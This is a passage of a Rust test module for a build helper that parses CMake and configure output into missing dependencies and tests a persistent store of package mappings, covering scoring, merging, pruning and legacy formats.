        assert!(printed_usage("Usage: ./build.sh [-1][-b]"));
        assert!(printed_usage("usage: script.py [-h]"));
        assert!(!printed_usage("Building target all"));

        // Recorded: "Neither webkit2gtk-4.1 nor webkit2gtk-4.0 was found."
        // Both names are pkg-config modules and must be resolved one by one -
        // no distribution package name can be derived from them.
        let deps = analyze_output(
            "CMake Error at src/example/CMakeLists.txt:992 (message):\n  Neither \
             webkit2gtk-4.1 nor webkit2gtk-4.0 was found.\n",
        );
        for module in ["webkit2gtk-4.1", "webkit2gtk-4.0"] {
            assert!(
                deps.iter()
                    .any(|dep| matches!(dep, MissingDep::PkgConfig(name) if name == module)),
                "{module} fehlt in {deps:?}"
            );
        }

        // Recorded from a project whose own helper prints "Failed to find XercesC"
        // instead of CMake's "Could NOT find".
        let deps = analyze_output(
            "CMake Error at /usr/share/cmake/Modules/FindPackageHandleStandardArgs.cmake:290:\n  \
             Failed to find XercesC (missing: XercesC_LIBRARY XercesC_INCLUDE_DIR).\n",
        );
        assert!(
            deps.iter()
                .any(|dep| matches!(dep, MissingDep::CMakeModule(name) if name == "XercesC")),
            "{deps:?}"
        );

        // Recorded: CMake names a target here, not a dependency.
        let deps = analyze_output(
            "CMake Error at CMakeLists.txt:352 (get_property):\n  \
             get_property could not find TARGET GLEW::glew_s.  Perhaps it has \
             not yet been created.",
        );
        assert!(
            !deps
                .iter()
                .any(|dep| matches!(dep, MissingDep::CMakeModule(name) if name == "TARGET")),
            "{deps:?}"
        );
        assert_eq!(classify_failure("something odd"), FailureKind::Unknown);
    }

    #[test]
    fn shell_configure_checks_become_dependencies() {
        let output = "Checking for package libcurl using curl-config... not found\n\
                      Checking for package libxml-2.0... not found\n\
                      Checking for package stfl... not found\n\
                      Checking for command asciidoctor... not found\n\
                      Checking for command cargo... not found\n\
                      Checking for package json... not found\n\
                      Checking for package ncursesw... not found\n\
                      You need package ncursesw in order to compile this program.\n";
        let deps = analyze_output(output);
        // Only the explicit requirement is a missing dependency: the "Checking
        // for ... not found" lines also name alternatives (json vs json-c) and
        // optional features.
        assert!(
            deps.contains(&MissingDep::PkgConfig("ncursesw".to_string())),
            "{deps:?}"
        );
        for tool in ["asciidoctor", "cargo"] {
            assert!(
                deps.contains(&MissingDep::Tool(tool.to_string())),
                "{tool} fehlt in {deps:?}"
            );
        }
        // The package checks name alternatives (json vs json-c); they are not
        // missing dependencies.
        assert!(!deps.iter().any(
            |dep| matches!(dep, MissingDep::PkgConfig(name) if name == "json" || name == "stfl")
        ));
    }

    #[test]
    fn dependencies_learn_with_evidence_and_score() {
        let path = temp_mapping_path("deps");
        let mut store = MappingStore::from_path(path.clone());
        let dep = MissingDep::CMakeModule("ExampleModule".into());

        assert!(store.lookup_dependency("arch", &dep).is_none());
        store.learn_dependency(
            "arch",
            &dep,
            "example-package",
            true,
            "ExampleModuleConfig.cmake",
        );

        let found = store.lookup_dependency("arch", &dep).unwrap();
        assert_eq!(found.package, "example-package");
        assert!(found.verified);
        assert_eq!(found.score, 1);
        assert_eq!(found.evidence, "ExampleModuleConfig.cmake");
        assert_eq!(store.explained_dependencies().len(), 1);

        // The same package name strengthens the mapping.
        store.learn_dependency(
            "arch",
            &dep,
            "example-package",
            true,
            "ExampleModuleConfig.cmake",
        );
        assert_eq!(store.lookup_dependency("arch", &dep).unwrap().score, 2);

        // Three failures remove the mapping again.
        for _ in 0..3 {
            store.penalize_dependency("arch", &dep, "example-package");
        }
        assert!(store.lookup_dependency("arch", &dep).is_none());

        // Another kind = its own key.
        let tool = MissingDep::Tool("example-tool".into());
        assert!(store.lookup_dependency("arch", &tool).is_none());
        let _ = fs::remove_file(path);
    }

    #[test]
    fn learned_dependencies_survive_restart() {
        let path = temp_mapping_path("persist");
        let dep = MissingDep::Header("example.h".into());
        {
            let mut store = MappingStore::from_path(path.clone());
            store.learn_dependency(
                "debian",
                &dep,
                "libexample-dev",
                true,
                "/usr/include/example.h",
            );
        }

        let mut store = MappingStore::from_path(path.clone());
        let entry = store.lookup_dependency("debian", &dep).unwrap();
        assert_eq!(entry.package, "libexample-dev");
        assert!(entry.verified);
        assert_eq!(entry.evidence, "/usr/include/example.h");
        assert_eq!(entry.score, 1);
        // Another distribution family = its own key.
        assert!(store.lookup_dependency("arch", &dep).is_none());
        let _ = fs::remove_file(path);
    }

    #[test]
    fn parallel_stores_lose_no_learnings() {
        let path = temp_mapping_path("merge");
        let mut first = MappingStore::from_path(path.clone());
        let mut second = MappingStore::from_path(path.clone());

        first.learn("arch", "Alpha", "alpha-pkg");
        second.learn("arch", "Beta", "beta-pkg");

        let mut merged = MappingStore::from_path(path.clone());
        assert_eq!(merged.get("arch", "Alpha").as_deref(), Some("alpha-pkg"));
        assert_eq!(merged.get("arch", "Beta").as_deref(), Some("beta-pkg"));

        // A learned mapping cancels an intermittent negative entry.
        first.learn_negative("arch", "gamma-pkg");
        second.learn("arch", "Gamma", "gamma-pkg");
        let mut merged = MappingStore::from_path(path.clone());
        assert_eq!(merged.get("arch", "Gamma").as_deref(), Some("gamma-pkg"));
        assert!(!merged.is_negative("arch", "gamma-pkg"));

        let _ = fs::remove_file(path);
    }

    #[test]
    fn cleared_profile_is_not_restored() {
        let path = temp_mapping_path("clear");
        let url = "https://example.invalid/example-app";
        let mut store = MappingStore::from_path(path.clone());
        store.mark_incomplete_strategy(url, "Default");
        assert!(store.is_incomplete_strategy(url, "Default"));
        store.clear_incomplete_strategy(url, "Default");
        assert!(!store.is_incomplete_strategy(url, "Default"));

        let reloaded = MappingStore::from_path(path.clone());
        assert!(!reloaded.is_incomplete_strategy(url, "Default"));

        let _ = fs::remove_file(path);
    }

    #[test]
    fn learning_store_is_bounded_deterministically() {
        let path = temp_mapping_path("prune");
        let mut store = MappingStore::from_path(path.clone());
        let total = MAX_NEGATIVE_ENTRIES + 10;
        for index in 0..total {
            let package = format!("arch|pkg-{:04}", index);
            store.negative_cache.push(package.clone());
            store
                .last_used
                .insert(format!("negative:{}", package), index as u64);
        }
        store.save();

        assert_eq!(store.negative_cache.len(), MAX_NEGATIVE_ENTRIES);
        assert!(!store.is_negative("arch", "pkg-0000"));
        assert!(store.is_negative("arch", &format!("pkg-{:04}", total - 1)));
        assert!(!lock_path_for(&path).exists(), "lock file must be removed");
        assert!(!temp_path_for(&path).exists(), "temp file must be removed");

        let _ = fs::remove_file(path);
    }

    #[test]
    fn duplicate_legacy_entries_are_cleaned_up() {
        let path = temp_mapping_path("dedupe");
        fs::write(
            &path,
            r#"{"deps":{"debian|header|foo.h":{"package":"libfoo-dev","verified":true,"evidence":"/usr/include/foo.h","score":2,"last_seen":1},"debian|unknown|foo.h":{"package":"libfoo-dev","verified":false,"evidence":"legacy","score":0,"last_seen":0}}}"#,
        )
        .unwrap();
        let store = MappingStore::from_path(path.clone());
        assert_eq!(store.explained_dependencies().len(), 1);
        let _ = fs::remove_file(path);
    }

    #[test]
    fn learning_store_stays_backward_compatible() {
        let path = temp_mapping_path("legacy");
        fs::write(&path, "{\"arch:Legacy\":\"legacy-pkg\"}").unwrap();
        let mut store = MappingStore::from_path(path.clone());
        assert_eq!(store.get("arch", "Legacy").as_deref(), Some("legacy-pkg"));
        let json = fs::read_to_string(&path).unwrap();
        assert!(json.contains("\"packages\""));
        let _ = fs::remove_file(path);
    }
}
